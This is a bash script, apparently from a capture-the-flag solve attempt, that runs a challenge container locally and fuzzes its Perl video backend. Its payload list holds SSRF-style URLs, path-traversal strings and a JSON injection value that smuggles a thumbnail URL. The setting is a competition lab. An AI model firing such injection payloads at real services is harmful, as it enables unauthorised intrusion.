#!/usr/bin/env bash
set -euo pipefail

ROOT="/Users/jeromequeck/CTF/competitions/nhnc-2026/challenges/legendyang/watch-tv"
ATTEMPT="$ROOT/solve/attempt-codex-05"
OUT="$ATTEMPT/backend_thumbnail_fuzzer"
IMG="watchtv-local-runtime:attempt-codex-05"
CTR="watchtv-backend-fuzz-$$"

rm -rf "$OUT"
mkdir -p "$OUT"

cleanup() {
  docker rm -f "$CTR" >/dev/null 2>&1 || true
}
trap cleanup EXIT

cat >"$OUT/payloads.tsv" <<'EOF'
search	chal:8080/hitme
search	http://chal:8080/hitme
search	https://chal:8080/hitme
search	//chal:8080/hitme
search	/api/v1/search?q=x
search	../api/v1/search?q=x
search	%2Fapi%2Fv1%2Fsearch%3Fq%3Dx
search	"},{ "videoThumbnails":[{"url":"http://chal:8080/hitme"}] },{"
search	ytsearch:chal:8080/hitme
search	site:chal:8080/hitme
channel	chal:8080/hitme
channel	http://chal:8080/hitme
channel	https://chal:8080/hitme
channel	//chal:8080/hitme
channel	@chal:8080/hitme
channel	@http://chal:8080/hitme
channel	/channel/chal:8080/hitme
channel	/c/chal:8080/hitme
channel	../api/v1/search?q=x
channel	%2e%2e%2fapi%2fv1%2fsearch%3fq%3dx
channel	UCXuqSBlHAE6Xw-yeJA0Tunw
channel	-foo
channel	:foo
channel	#foo
EOF

docker run -d --platform linux/amd64 --name "$CTR" "$IMG" >/dev/null

for i in $(seq 1 90); do
  if [ "$(docker inspect -f '{{.State.Running}}' "$CTR" 2>/dev/null || echo false)" != "true" ]; then
    echo "container exited early" >"$OUT/container_error.txt"
    docker logs "$CTR" >>"$OUT/container_error.txt" 2>&1 || true
    exit 1
  fi
  one="$(docker exec "$CTR" bash -lc 'find /tmp -maxdepth 1 -type d -name "onefile_*" | head -n 1' 2>/dev/null || true)"
  if [ -n "$one" ] && docker exec "$CTR" test -f "$one/backend/yt_api.pl"; then
    break
  fi
  sleep 1
done

docker cp "$OUT/payloads.tsv" "$CTR:/tmp/payloads.tsv"

docker exec "$CTR" bash -lc '
set -e
one="$(find /tmp -maxdepth 1 -type d -name "onefile_*" | head -n 1)"
cd "$one"
export PERL5LIB="$one/perl_lib/lib/perl5"
idx=0
while IFS="$(printf "\t")" read -r cmd payload; do
  idx=$((idx+1))
  printf "===CASE %03d cmd=%s payload=%s===\n" "$idx" "$cmd" "$payload"
  perl backend/yt_api.pl "$cmd" "$payload" >"/tmp/case_${idx}.json" 2>"/tmp/case_${idx}.err" || true
  printf -- "---stderr---\n"; sed -n "1,20p" "/tmp/case_${idx}.err"
  printf -- "---thumbs---\n"
  python3 - "$idx" <<PY
import json, sys
idx = sys.argv[1]
raw = open(f"/tmp/case_{idx}.json", "rb").read()
print("bytes", len(raw))
try:
    data = json.loads(raw)
except Exception as e:
    print("json_error", repr(e), raw[:240])
    raise SystemExit
for i, item in enumerate(data[:5] if isinstance(data, list) else []):
    thumbs = item.get("videoThumbnails") or []
    urls = []
    for th in thumbs[:3]:
        if isinstance(th, dict):
            urls.append(th.get("url"))
        else:
            urls.append(str(th))
    print(i, item.get("videoId"), item.get("title"), urls)
PY
done </tmp/payloads.tsv
' >"$OUT/results.txt" 2>&1 || true

docker logs "$CTR" >"$OUT/container.log" 2>&1 || true
echo "[done] wrote $OUT/results.txt"
